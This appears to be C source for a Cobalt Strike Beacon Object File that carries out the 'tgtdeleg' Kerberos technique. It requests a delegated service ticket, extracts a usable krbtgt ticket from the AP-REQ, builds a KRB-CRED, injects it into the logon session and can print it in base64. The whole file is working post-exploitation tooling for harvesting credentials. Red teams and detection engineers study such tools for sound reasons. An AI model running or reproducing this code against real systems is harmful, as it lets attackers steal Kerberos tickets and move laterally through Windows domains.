/*
 * bof-tgtdeleg [target] [export]
 *
 * Ask the local Kerberos package for a service ticket while requesting
 * delegation.  The AP-REQ that comes back carries a krbtgt ticket usable in a
 * KRB-CRED (the "tgtdeleg" technique).
 *
 * The ticket is submitted to the current logon session by default.  Pass the
 * second argument as 1 to print a base64 KRB-CRED for offline use; the blob is
 * never printed unless explicitly requested.
 *
 * Requirements: an interactive or network logon with a TGT cached by LSA.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include "kerbhelp.h"

#ifndef SEC_E_OK
#define SEC_E_OK ((SECURITY_STATUS)0x00000000L)
#endif
#ifndef SEC_I_CONTINUE_NEEDED
#define SEC_I_CONTINUE_NEEDED ((SECURITY_STATUS)0x00090312L)
#endif

void go(char *args, int alen)
{
    datap parser;
    char *target = "";
    int tlen = 0, export = 0;
    char spn[512];
    CredHandle cred;
    CtxtHandle ctx;
    TimeStamp expiry;
    SecBuffer outbuf;
    SecBufferDesc outdesc;
    ULONG attrs = 0;
    SECURITY_STATUS ss;
    unsigned char *apr = NULL;
    int aprlen = 0;
    const unsigned char *ticket = NULL;
    int ticketlen = 0;
    unsigned char *krb = NULL;
    int krblen = 0;
    NTSTATUS st;

    BeaconDataParse(&parser, args, alen);
    target = BeaconDataExtract(&parser, &tlen);
    export = BeaconDataInt(&parser);
    if (!target || !target[0]) target = "cifs/localhost";

    bof_memzero(&cred, sizeof(cred));
    bof_memzero(&ctx, sizeof(ctx));
    bof_memzero(&expiry, sizeof(expiry));

    if (bof_strstr(target, "/") || bof_strstr(target, "\\"))
        bof_strncpy(spn, target, sizeof(spn));
    else
        bof_snprintf(spn, sizeof(spn), "cifs/%s", target);

    BeaconPrintf(CALLBACK_OUTPUT, "================ TGT delegation ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] SPN: %s\n", spn);

    ss = SECUR32$AcquireCredentialsHandleA(NULL, (LPSTR)"Kerberos",
                                           SECPKG_CRED_OUTBOUND, NULL, NULL,
                                           NULL, NULL, &cred, &expiry);
    if (ss != SEC_E_OK) {
        bof_error_hresult("AcquireCredentialsHandle(Kerberos)", ss,
                          "no Kerberos credential is available in this logon session");
        return;
    }

    apr = (unsigned char *)KERNEL32$VirtualAlloc(NULL, 65536,
              MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!apr) {
        SECUR32$FreeCredentialsHandle(&cred);
        bof_error_win32("VirtualAlloc(AP-REQ)", ERROR_NOT_ENOUGH_MEMORY,
                        "cannot allocate the output token buffer");
        return;
    }

    outbuf.cbBuffer = 65536;
    outbuf.BufferType = SECBUFFER_TOKEN;
    outbuf.pvBuffer = apr;
    outdesc.ulVersion = SECBUFFER_VERSION;
    outdesc.cBuffers = 1;
    outdesc.pBuffers = &outbuf;

    ss = SECUR32$InitializeSecurityContextA(&cred, NULL, spn,
              ISC_REQ_DELEGATE | ISC_REQ_MUTUAL_AUTH,
              0, SECURITY_NATIVE_DREP, NULL, 0, &ctx, &outdesc,
              &attrs, &expiry);
    if (ss != SEC_E_OK && ss != SEC_I_CONTINUE_NEEDED) {
        bof_error_hresult("InitializeSecurityContext(Kerberos)", ss,
                          "the KDC refused the delegation request; check the SPN and logon type");
        bof_error_context("spn", spn);
        SECUR32$FreeCredentialsHandle(&cred);
        KERNEL32$VirtualFree(apr, 0, MEM_RELEASE);
        return;
    }

    aprlen = (int)outbuf.cbBuffer;
    if (aprlen <= 0) {
        bof_error_text("InitializeSecurityContext", "empty AP-REQ output token");
        goto done;
    }

    if (bof_kerb_apreq_ticket(apr, aprlen, &ticket, &ticketlen) != 0) {
        bof_error_text("AP-REQ parse",
                       "no [APPLICATION 1] Ticket found in the output token");
        bof_error_num("token_bytes", (unsigned long long)aprlen);
        goto done;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
                 "[+] extracted ticket (%d bytes) from a %d byte delegation AP-REQ\n",
                 ticketlen, aprlen);

    krb = (unsigned char *)KERNEL32$VirtualAlloc(NULL, ticketlen + 256,
              MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!krb) {
        bof_error_win32("VirtualAlloc(KRB-CRED)", ERROR_NOT_ENOUGH_MEMORY,
                        "cannot allocate the KRB-CRED buffer");
        goto done;
    }
    krblen = bof_kerb_make_krbcred(ticket, ticketlen, krb, ticketlen + 256);
    if (krblen <= 0) {
        bof_error_text("KRB-CRED build", "DER length overflow");
        goto done;
    }

    {
        LUID luid;
        luid.LowPart = 0;
        luid.HighPart = 0;
        st = bof_kerb_submit(krb, krblen, luid);
    }
    if (st >= 0) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[+] KRB-CRED (%d bytes) submitted to the current logon session\n",
                     krblen);
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] use bof-klist to confirm the krbtgt ticket\n");
    } else {
        bof_error_ntstatus("LsaCallAuthenticationPackage(KerbSubmitTicket)",
                           st, "the Kerberos package rejected the KRB-CRED");
    }

    if (export) {
        char *b64 = (char *)KERNEL32$VirtualAlloc(NULL, (krblen * 2) + 64,
                        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (b64) {
            int n = bof_b64_encode(krb, krblen, b64, (krblen * 2) + 64);
            if (n > 0) {
                BeaconPrintf(CALLBACK_OUTPUT, "KRB-CRED-BASE64:\n");
                BeaconPrintf(CALLBACK_OUTPUT, "%s\n", b64);
            }
            KERNEL32$VirtualFree(b64, 0, MEM_RELEASE);
        }
    } else {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] rerun with export=1 to print the KRB-CRED in base64\n");
    }

done:
    if (krb) {
        bof_memzero(krb, ticketlen + 256);
        KERNEL32$VirtualFree(krb, 0, MEM_RELEASE);
    }
    bof_memzero(apr, 65536);
    KERNEL32$VirtualFree(apr, 0, MEM_RELEASE);
    SECUR32$FreeCredentialsHandle(&cred);
    SECUR32$DeleteSecurityContext(&ctx);
}
